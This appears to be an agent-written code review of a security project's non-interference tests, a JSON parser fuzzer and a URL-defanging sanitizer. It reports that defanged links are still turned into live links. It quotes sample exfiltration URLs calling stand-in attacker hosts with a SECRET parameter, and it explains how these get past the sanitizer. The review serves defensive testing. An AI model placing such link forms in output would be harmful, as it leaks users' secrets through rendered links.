# WP-F reviews WP-D (MA5 non-interference, NCJ fuzzer, disarm fuzzer, ratchet)

Reviewed: branch `wp-d`, c560c29, from a scratch copy at `/private/tmp/claude-502/dscratch` (nothing written into WP-D's
tree). `make -f mk/wp-d.mk test-d`: **18 passed** (48 s). Probes below were run against that copy.

Verdict: MA5 and the NCJ fuzzer are real tests that can fail, but both have narrower guarantees than the prose claims.
The disarm result is worse than reported: **defanged URLs are re-linked by linkify renderers**, so C4 and G-DISARM do
not hold as written.

## Blockers

**B1. `defang` does not stop linkification: every defanged bare URL survives as `<a href>` (C4, N14).**
`py/airlock/disarm.py:47-50` (docstring says "non-linkifiable"). Probe on markdown-it-py `gfm-like`:

| disarm output | rendered |
|---|---|
| `http[:]//attacker.example/c?d=SECRET` | `http[:]<a href="//attacker.example/c?d=SECRET">//attacker.example/c?d=SECRET</a>` |
| `www[.]attacker.com` | `www[.]<a href="http://attacker.com">attacker.com</a>` |
| `attacker.com/x?d=1`, `a@attacker.com`, `ftp.attacker.com/x`, `<//h>` | untouched, linkified |

The exfil payload (`d=SECRET`) is intact in a live, scheme-relative link. WP-D's contract request describes this as a
"protocol-relative `//host`" corner case. It is the general case: 688 of 3,000 inputs (23 %) survive in both linkify
renderers (`eval/fuzz/results/disarm.json`, table). The reproducer `//r.x` hides it because ddmin picks the shortest
input. A click is needed unless a client unfurls links, so impact is "click-to-leak", but PROFILE C4 names "autolink" and
N14 says an unminted URL is inert text. **Fix** (WP-B, `disarm.py`): after a scheme or `www.`, also break the authority:
defang `//` (`[:]/[/]` or `[//]`) and every dot of a host-like token (`attacker[.]example`), add a bare `//host` rule to
`RE_BARE_URL`/`RE_AUTOLINK` (anchor on start, whitespace or `([<`), and treat `host.tld/…` and `x@host.tld` as URLs.
Until fixed, G-DISARM must not be claimed, and the paper may say only "no auto-fetching element survives" (the image,
script and iframe classes do come out clean in all five renderers).

**B2. The pinned-finding test would let any new linkify-only survivor through.**
`tests/acceptance/test_fuzz_disarm.py:25`: `assert set(f["renderers"]) <= LINKIFY`. A regression that stops defanging
`https://...` in plain text produces exactly this signature (only linkify renderers see it), so it passes silently.
**Fix:** pin the one accepted class by content, e.g. every non-`KNOWN_VISIBLE_LOSS` finding's `fetchable <a href>` must
come from a reproducer matching `^(//|www\.|[\w-]+\.[a-z]{2,})` and assert the href never contains a scheme; after B1 is
fixed, delete the exemption entirely.

## Should-fix

**S1. MA5 does not compare teaching messages, yet Theorem 2 covers them.** `eval/ni/ni_diff.py:289` stores `_msg`;
`ni_diff.py:326` drops it from `compare`; `message_diffs` (`:332`) is only counted. `deny.py` states messages are built
from typed data only (Thm 2). I wrote a wrapper that appends 30 bytes of text to `Decision.message`: MA5 reported
**0 mismatching pairs** while `message_text_diffs` = 668. **Fix:** compare `_msg` (normalising handle ids through the
existing `id2ref` map), and assert `message_text_diffs == 0` in `tests/acceptance/test_ma5_ni.py`; add this mutant to
`broken.py`. The real gateway currently gives 0 over 5,000 pairs (`ni.json`), so this costs nothing.

**S2. Recipients, payload digests and disarm side-parts are not compared.** The docstring (`ni_diff.py:10`) lists
recipients; `run_state` never reads `r.recipients`. `_authority_args` (`:296`) removes payload arguments, and `_parts`
(`:306`) removes `*.disarm` parts. Decisions depending on them would still surface through `admitted`/`label`/`handles`,
so this is not hiding a known leak, but the exclusions are broader than the "excluded" list in `ni.json` (`:431`). **Fix:**
compare `recipients`; compare `payload_digest` equality only where both states carry the same text (control pairs), or
record "payload bytes excluded" in `excluded`; compare the *set of disarm rule names with counts of 0/non-0* rather than
dropping the parts.

**S3. Text-dependent admission is excluded without being listed.** `ni.json` `ingest_rejects: 0` over 5,000 pairs: no
pair ever exercised an ingestion reject, because generators avoid lone surrogates (`substitutions.py` docstring) and
the 1 MiB cap / depth limit (max string 4,000). Those are text-dependent admission decisions by design (availability), and
a reader of "0 mismatches" cannot tell. **Fix:** add them to `excluded` with the reason, and add one control test that
the same pair *does* differ when a surrogate is injected (shows the exclusion is the only reason).

**S4. T-EXT proposals and tool-output text are not exercised.** The step language has no `propose` step
(`ni_diff.py` `gen_steps`), and substitutions touch attacker messages only, not `tool:` parts (`read_inbox`, `recall`).
Prop handles are the one place text bytes legitimately feed a typed value, which is where Thm 2 is most likely to be
stressed. **Fix:** add `{"propose": ...}` steps (the `Gateway.propose` contract) with text-derived proposals and compare
handle kind/type/refs and every downstream decision; substitute text inside tool results through the fake tools.

**S5. Mutants are all boundary wrappers and are caught at the first pair.** `eval/ni/broken.py:78`. They prove the
harness can fail, not how sensitive it is. **Fix:** report `first_mismatch_at` per mutant in the test output and add a
rare-trigger mutant (e.g. text matching `^h[a-z2-7]{10}$` only, 1 in thousands) to show 5,000 pairs is enough.

**S6. Oracle independence is overstated.** `eval/fuzz/spec_oracle.py:110` uses CPython `json.loads` with the same hooks
as `py/airlock_ncj/parser.py:157`, so both inherit the decoder's behaviour (escape handling, number grammar, duplicate
handling after unescaping). Inputs come from five bases and 14 mutators that mirror the N1 clause list, so the check is
circular on coverage. It is a good regression harness, but "NCJ matches the frozen spec oracle on every input" means
"on accept/reject, for N1-shaped mutations". It also never checks N2 bytes, the C1 fixpoint or N3 digests. **Fix:** word
the claim that way in `README.md` and the paper; add a hand-written RFC 8259 tokenizer (about 80 lines, no `json`) for
the oracle, and an N2 round-trip property (`parse(canonical) == parse`, fixpoint) over accepted inputs.

**S7. 9 code mismatches are reported but neither asserted nor explained.** `ncj_fuzz.py:235`, `ncj.json`
(`ncj_vs_oracle_code_mismatches: 9`). I reproduced them: all are inputs with two violations (e.g. envelope DUP plus
`submessages:[null]`) where PROFILE N1 gives no precedence, so NCJ and the oracle pick different codes. **Fix:** state a
precedence in PROFILE N1 (or compare code *sets*), then assert 0.

**S8. The oracle is frozen only by convention.** `eval/fuzz/README.md` says nobody edits it; `ratchet.verify`
(`ratchet.py`) pins the found vectors, not `spec_oracle.py`, the HTML judge, or the NI comparison.
`spec_oracle.py:4` cites `docs-dev/fuzz-ratchet.md`, which does not exist. **Fix:** commit a sha256 pin file for the three
oracle sources and test it (changes need a deliberate pin update in review); create the doc or fix the reference.

**S9. Bare-domain finding is claimed but never generated.** The contract request reports `x.com` linkification, but
`disarm_fuzz._pieces` only emits `//host` and `www.` forms; `attacker.example` has an unknown TLD so it never
linkifies. **Fix:** add pieces with known TLDs (`attacker.com/p`, `a@attacker.com`, `ftp.attacker.com`) so the fuzzer
finds it itself.

**S10. Renderer coverage and oracle are weaker than C4's wording; say so.** C4 names markdown-it or cmark-gfm. cmark-gfm is
not installed, and the oracle is Python `html.parser`, not a browser tokenizer, so malformed-tag parsing differences
(`<svg><style>`, CDATA, `<?`) are untested. `headless_browser: False` is recorded honestly, which is good. **Fix:** keep the
flag in every report, add cmark-gfm (apt, Docker path) and the Chromium trace when available, and write "syntactic
oracle, 5 Python renderers" in the paper's C4 sentence.

## Nits

- N1. `tests/acceptance/` is WP-M's directory (CONTRIBUTING-agents.md); WP-D's three test files live there. Move to
  `eval/fuzz/tests/` and `eval/ni/tests/` or record the exception.
- N2. Found vectors live in `eval/fuzz/found/`, not `spec/vectors/` (plan §B.3, `fuzz-found/`), so
  `spec/tools/validate_vectors.py` and `airlock_conform.differential.load_corpus` never see them. I validated all 133
  against `vector.schema.json` and NCJ myself: 0 schema errors, 0 expectation mismatches (69 `ok`, 64 `reject`), and
  two `run(500, seed=7, append=True)` runs into fresh directories give byte-identical reports and `MANIFEST`s. They
  are valid and deterministic; request that the validator and conformance corpus include `eval/fuzz/found`.
- N3. Over-removal (`[](data:VIS0)`, `[r]: u trailing words`): agree with "low, fail-closed". The removed text is kept in
  the inert side-part with a receipt, so C4's "visible text preserved" holds if the receipt part is shown; say that.
- N4. `requirements`: `linkify-it-py` is "pin whatever resolves" (`wp-d.md` #1). Pin it (and mistune, commonmark) in
  `constraints.txt`, since B1 depends on linkify behaviour.
- N5. `ratchet.verify` detects edits and unlisted files but not deletion of a file together with its MANIFEST line;
  rely on git, or chain the MANIFEST lines (each line hashes the previous).

## Checked and fine

- **MA5 can fail:** `id_lookup`, `inband_label`, `manifest_word` are each caught within the 1,500-pair budget and minimised
  to at most 3 steps (`test_ma5_ni.py`); the live-id reproducer is the live handle id itself. 5,000 pairs, 0 mismatches,
  56,464 steps, 13,712 admitted, 6,010 door events, 13 tasks, 9 text classes: non-trivial.
- Lone surrogates: correctly excluded (NCJ rejects them at the edge; covered by the NCJ fuzzer's `surrogate` class and
  the oracle). Disarm side-parts and payload bytes do not appear to hide interference in today's gateway (see S2).
- **Ratchet and hook:** no network, subprocess or model call anywhere in `eval/fuzz` or `eval/ni` (grep for socket, urllib,
  requests, subprocess, exec, eval: none). `propose_seeds` only queues bytes (cap 64 KiB); seeds are judged by the same
  oracle; nothing in the ratchet can edit the oracle, though only convention prevents it (S8).
- Oracle can fail on a broken parser/disarm: `test_oracle_can_disagree_with_a_broken_parser`,
  `test_oracle_can_fail_on_a_broken_disarm`.
